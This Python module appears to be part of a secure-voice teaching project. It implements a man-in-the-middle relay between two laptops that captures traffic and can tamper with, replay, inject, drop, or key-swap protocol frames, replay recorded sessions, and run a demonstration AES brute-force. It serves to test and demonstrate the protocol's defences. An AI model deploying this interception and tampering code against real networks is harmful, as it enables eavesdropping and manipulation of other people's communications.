"""Man-in-the-Middle laptop (Laptop 2): relay + passive and active attacks.

The MITM sits between the two endpoints and relays every frame, in both directions:

    Laptop 1 --(port 12347)--> MITM --> Laptop 3:12347      route "L1->L3"
    Laptop 3 --(port 12348)--> MITM --> Laptop 1:12347      route "L3->L1"

    python -m securevoice.mitm --laptop1 192.168.1.10 --laptop3 192.168.1.30

Attack modes (switch at any time, apply to both routes):
    pass      forward unchanged; capture everything          (passive attack)
    tamper    flip one bit inside the encrypted voice         (active: modification)
    replay    forward the packet, then send it a second time  (active: replay)
    inject    forward the packet, then add a forged packet    (active: injection)
    keyswap   replace the handshake with the MITM's own keys  (active: key substitution)
    drop      swallow voice packets                           (active: denial of service)

Other commands:
    analyze [n]       statistics + pattern attack on captured traffic (last n sessions)
    bruteforce [sec]  known-plaintext AES-256 key search on the last captured message
    resend            replay the last recorded session on a NEW connection
    status            show mode and captured sessions
    q                 quit
"""
from __future__ import annotations

import argparse
import json
import os
import socket
import struct
import threading
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable

from . import cryptanalysis as ca
from .crypto_layers import create_handshake, generate_rsa_keypair
from .protocol import (AES_HELLO, CHALLENGE, HANDSHAKE, MESSAGE, ConnectionClosed,
                       ProtocolError, read_frame, write_frame)

MODES = ("pass", "tamper", "replay", "inject", "keyswap", "drop")
FRAME_NAMES = {CHALLENGE: "CHALLENGE", HANDSHAKE: "HANDSHAKE", MESSAGE: "MESSAGE",
               AES_HELLO: "AES_HELLO"}


@dataclass
class Route:
    name: str
    listen_port: int
    target_host: str
    target_port: int
    port: int = 0                 # actual bound port (useful when listen_port = 0)


@dataclass
class Frame:
    direction: str                # "client->server" or "server->client"
    ftype: int
    payload: bytes
    t: float


@dataclass
class Session:
    route: str
    client: str
    started: float = field(default_factory=time.time)
    frames: list[Frame] = field(default_factory=list)
    actions: list[str] = field(default_factory=list)
    path: Path | None = None

    def first(self, ftype: int) -> bytes | None:
        return next((f.payload for f in self.frames if f.ftype == ftype), None)

    def messages(self) -> list[bytes]:
        return [f.payload for f in self.frames
                if f.ftype == MESSAGE and f.direction == "client->server"]


class MITM:
    def __init__(self, routes: list[Route], mode: str = "pass",
                 bind_host: str = "0.0.0.0", capture_dir: str | Path = "captures",
                 on_event: Callable[[str], None] | None = None):
        self.routes = routes
        self._bind_host = bind_host
        self._capture_dir = Path(capture_dir)
        self._on_event = on_event or (lambda text: print(text, flush=True))
        self._mode = "pass"
        self.mode = mode
        self._stop = threading.Event()
        self._socks: list[socket.socket] = []
        self._lock = threading.Lock()
        self.sessions: list[Session] = []
        self._evil_key = generate_rsa_keypair()        # the attacker's own RSA key
        self.last_analysis: ca.Analysis | None = None    # for the GUI
        self.last_ciphertext: bytes = b""
        self.last_bruteforce: ca.BruteForceResult | None = None

    # ------------------------------------------------------------ control
    @property
    def mode(self) -> str:
        return self._mode

    @mode.setter
    def mode(self, value: str) -> None:
        if value not in MODES:
            raise ValueError(f"unknown mode {value!r}; choose from {', '.join(MODES)}")
        self._mode = value

    def log(self, text: str) -> None:
        self._on_event(f"[{time.strftime('%H:%M:%S')}] {text}")

    def start(self) -> None:
        self._capture_dir.mkdir(parents=True, exist_ok=True)
        for r in self.routes:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            if os.name != "nt":
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((self._bind_host, r.listen_port))
            s.listen(5)
            s.settimeout(0.5)
            r.port = s.getsockname()[1]
            self._socks.append(s)
            threading.Thread(target=self._accept_loop, args=(s, r), daemon=True).start()
            self.log(f"route {r.name}: listening on port {r.port} -> "
                     f"{r.target_host}:{r.target_port}")
        self.log(f"mode = {self.mode}")

    def stop(self) -> None:
        self._stop.set()
        for s in self._socks:
            s.close()

    # ------------------------------------------------------------ relay
    def _accept_loop(self, lsock: socket.socket, route: Route) -> None:
        while not self._stop.is_set():
            try:
                conn, addr = lsock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._relay, args=(conn, addr, route), daemon=True).start()

    def _relay(self, conn: socket.socket, addr, route: Route) -> None:
        sess = Session(route.name, f"{addr[0]}:{addr[1]}")
        mode = self.mode                                  # one mode per session
        target_host = route.target_host
        self.log(f"{route.name}: connection from {sess.client} (mode {mode}) -> {target_host}")
        try:
            up = socket.create_connection((target_host, route.target_port), timeout=10)
        except OSError as exc:
            self.log(f"{route.name}: cannot reach {target_host}:{route.target_port}: {exc}")
            conn.close()
            return
        conn.settimeout(120)
        up.settimeout(120)

        def downstream():                                 # server -> client (challenge)
            try:
                while True:
                    ftype, payload = read_frame(up)
                    sess.frames.append(Frame("server->client", ftype, payload, time.time()))
                    write_frame(conn, ftype, payload)
            except (ConnectionClosed, ProtocolError, OSError):
                pass

        t = threading.Thread(target=downstream, daemon=True)
        t.start()
        try:
            while True:
                try:
                    ftype, payload = read_frame(conn)
                except ConnectionClosed:
                    break
                sess.frames.append(Frame("client->server", ftype, payload, time.time()))
                self._forward(up, ftype, payload, mode, sess)
        except (ProtocolError, OSError) as exc:
            self.log(f"{route.name}: relay stopped: {exc}")
        finally:
            try:
                up.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            t.join(timeout=3)
            up.close()
            conn.close()
            self._finish(sess)

    def _forward(self, up: socket.socket, ftype: int, payload: bytes, mode: str,
                 sess: Session) -> None:
        name = FRAME_NAMES.get(ftype, str(ftype))
        if ftype == HANDSHAKE and mode == "keyswap":
            challenge = sess.first(CHALLENGE) or b""
            _, forged = create_handshake(self._evil_key, self._evil_key.public_key(), challenge)
            write_frame(up, HANDSHAKE, forged)
            self._act(sess, "keyswap: replaced the handshake with MITM-signed session keys")
            return
        if ftype != MESSAGE:
            write_frame(up, ftype, payload)
            self._act(sess, f"forwarded {name} ({len(payload)} B)", quiet=True)
            return

        pkt = ca.parse_packet(payload)
        info = f"MESSAGE seq={pkt.seq} ({len(payload):,} B, ~{ca.estimated_duration(len(pkt.ciphertext)):.0f} s audio)"
        if mode == "drop":
            self._act(sess, f"drop: swallowed {info}")
        elif mode == "tamper":
            bad = bytearray(payload)
            pos = min(len(bad) - 33, 8 + 16 + 100)        # inside the ciphertext
            bad[pos] ^= 0x01
            write_frame(up, MESSAGE, bytes(bad))
            self._act(sess, f"tamper: flipped 1 bit at byte {pos} of {info}")
        elif mode == "replay":
            write_frame(up, MESSAGE, payload)
            write_frame(up, MESSAGE, payload)
            self._act(sess, f"replay: forwarded {info} and sent it AGAIN")
        elif mode == "inject":
            write_frame(up, MESSAGE, payload)
            forged = (struct.pack(">Q", pkt.seq + 1) + os.urandom(16)
                      + os.urandom(len(pkt.ciphertext)) + os.urandom(32))
            write_frame(up, MESSAGE, forged)
            self._act(sess, f"inject: forwarded {info} + a forged packet seq={pkt.seq + 1}")
        else:
            write_frame(up, MESSAGE, payload)
            self._act(sess, f"pass: captured and forwarded {info}")

    def _act(self, sess: Session, text: str, quiet: bool = False) -> None:
        sess.actions.append(text)
        if not quiet:
            self.log(f"{sess.route}: {text}")

    def _finish(self, sess: Session) -> None:
        if not sess.frames:
            return
        stamp = time.strftime("%Y%m%d_%H%M%S", time.localtime(sess.started))
        with self._lock:
            self.sessions.append(sess)
            n = len(self.sessions)
        folder = self._capture_dir / f"{stamp}_{n:03d}_{sess.route.replace('>', '').replace('-', '_')}"
        folder.mkdir(parents=True, exist_ok=True)
        for i, f in enumerate(sess.frames, 1):
            side = "c2s" if f.direction == "client->server" else "s2c"
            (folder / f"{i:02d}_{side}_{FRAME_NAMES.get(f.ftype, f.ftype)}.bin").write_bytes(f.payload)
        (folder / "session.json").write_text(json.dumps({
            "route": sess.route, "client": sess.client, "started": sess.started,
            "frames": [{"dir": f.direction, "type": FRAME_NAMES.get(f.ftype, f.ftype),
                        "bytes": len(f.payload), "t": f.t} for f in sess.frames],
            "actions": sess.actions}, indent=2))
        sess.path = folder
        self.log(f"{sess.route}: session saved to {folder}")

    # ------------------------------------------------------------ attacks on demand
    def last_session(self, with_message: bool = True) -> Session | None:
        for s in reversed(self.sessions):
            if s.first(HANDSHAKE) and (s.messages() or not with_message):
                return s
        return None

    def resend_last_session(self) -> str:
        """Session replay: open a NEW connection and replay a recorded handshake + packets."""
        s = self.last_session()
        if not s:
            return "nothing recorded yet"
        route = next(r for r in self.routes if r.name == s.route)
        target_host = route.target_host
        with socket.create_connection((target_host, route.target_port), timeout=10) as c:
            c.settimeout(10)
            _, fresh = read_frame(c)
            old = s.first(CHALLENGE) or b""
            if s.first(HANDSHAKE) is not None:               # full mode: replay the signed handshake
                write_frame(c, HANDSHAKE, s.first(HANDSHAKE))
            elif s.first(AES_HELLO) is not None:             # AES-only mode: replay the salt
                write_frame(c, AES_HELLO, s.first(AES_HELLO))
            for m in s.messages():
                write_frame(c, MESSAGE, m)
            time.sleep(0.3)
        outcome = ("destination should reject it (challenge changed)"
                   if s.first(HANDSHAKE) is not None else
                   "no challenge/signature in 1-layer mode, so this replay is accepted")
        msg = (f"resend: replayed recorded session from {s.client} to "
               f"{target_host}:{route.target_port} (old challenge {old.hex()[:8]}..., "
               f"new challenge {fresh.hex()[:8]}...) - {outcome}")
        self.log(msg)
        return msg

    def analyze(self, last_n: int = 0, save_dir: Path | None = None) -> list[str]:
        sessions = [s for s in self.sessions if s.messages()]
        if last_n:
            sessions = sessions[-last_n:]
        packets = [m for s in sessions for m in s.messages()]
        if not packets:
            return ["no voice packets captured yet"]
        result = ca.analyze_packets(packets)
        self.last_analysis = result
        handshakes = [s.first(HANDSHAKE) for s in sessions if s.first(HANDSHAKE)]
        lines = ["== Passive attack report =="] + result.lines() + [
            f"RSA handshakes seen      : {len(handshakes)} x {len(handshakes[0]) if handshakes else 0} B "
            "(session keys are RSA-OAEP wrapped; private key never on the wire)",
            "conclusion: ciphertext is statistically indistinguishable from random; "
            "only size/timing metadata leaks."]
        out = save_dir or (sessions[-1].path or self._capture_dir)
        ct = ca.parse_packet(packets[-1]).ciphertext
        self.last_ciphertext = ct
        (Path(out) / "ciphertext_as_audio.wav").write_bytes(ca.ciphertext_as_wav(ct))
        if ca.save_histogram(None, ct, Path(out) / "ciphertext_histogram.png"):
            lines.append(f"saved histogram + ciphertext_as_audio.wav in {out}")
        (Path(out) / "analysis.txt").write_text("\n".join(lines) + "\n")
        for line in lines:
            self.log(line)
        return lines

    def bruteforce(self, seconds: float = 10.0, on_progress=None) -> list[str]:
        s = self.last_session()
        if not s:
            return ["no voice packets captured yet"]
        pkt = ca.parse_packet(s.messages()[-1])
        self.log(f"bruteforce: trying random AES-256 keys for {seconds:.0f} s "
                 "(test: first block must decrypt to 'RIFF....WAVE')")
        r = ca.bruteforce_aes256(pkt.iv, pkt.ciphertext, seconds, on_progress)
        self.last_bruteforce = r
        lines = [f"bruteforce: {r.tried:,} keys in {r.seconds:.1f} s = {r.rate:,.0f} keys/s",
                 f"bruteforce: key found: {'YES' if r.found_key else 'no'}",
                 f"bruteforce: expected time for 2^256 keys at this speed: {r.years_full_keyspace:.2e} years"]
        for line in lines:
            self.log(line)
        return lines


# ---------------------------------------------------------------- command line
def build_routes(laptop1: str, laptop3: str, port: int = 12347, back_port: int = 12348,
                 endpoint_port: int = 12347) -> list[Route]:
    return [Route("L1->L3", port, laptop3, endpoint_port),
            Route("L3->L1", back_port, laptop1, endpoint_port)]


def main() -> None:
    ap = argparse.ArgumentParser(prog="securevoice.mitm", description=__doc__.split("\n\n")[0])
    ap.add_argument("--laptop1", required=True, help="IP of Laptop 1 (source)")
    ap.add_argument("--laptop3", required=True, help="IP of Laptop 3 (destination)")
    ap.add_argument("--port", type=int, default=12347, help="MITM port for L1 -> L3 traffic")
    ap.add_argument("--back-port", type=int, default=12348, help="MITM port for L3 -> L1 traffic")
    ap.add_argument("--endpoint-port", type=int, default=12347, help="port the laptops listen on")
    ap.add_argument("--mode", default="pass", choices=MODES)
    ap.add_argument("--captures", default="captures")
    args = ap.parse_args()

    mitm = MITM(build_routes(args.laptop1, args.laptop3, args.port, args.back_port, args.endpoint_port),
                args.mode, capture_dir=args.captures)
    mitm.start()
    print("Attack modes" + __doc__.split("Attack modes")[1])
    try:
        while True:
            parts = input("mitm> ").strip().split()
            if not parts:
                continue
            cmd, rest = parts[0].lower(), parts[1:]
            try:
                if cmd == "q":
                    break
                elif cmd in MODES:
                    mitm.mode = cmd
                    print(f"mode = {cmd}")
                elif cmd == "mode" and rest:
                    mitm.mode = rest[0]
                    print(f"mode = {mitm.mode}")
                elif cmd == "analyze":
                    mitm.analyze(int(rest[0]) if rest else 0)
                elif cmd == "bruteforce":
                    mitm.bruteforce(float(rest[0]) if rest else 10.0)
                elif cmd == "resend":
                    mitm.resend_last_session()
                elif cmd == "status":
                    print(f"mode = {mitm.mode}; {len(mitm.sessions)} session(s) captured")
                    for s in mitm.sessions[-10:]:
                        print(f"  {s.route} from {s.client}: {len(s.messages())} msg -> {s.path}")
                else:
                    print("commands: pass|tamper|replay|inject|keyswap|drop, analyze [n], "
                          "bruteforce [sec], resend, status, q")
            except (ValueError, OSError) as exc:
                print("error:", exc)
    except (EOFError, KeyboardInterrupt):
        pass
    finally:
        mitm.stop()


if __name__ == "__main__":
    main()
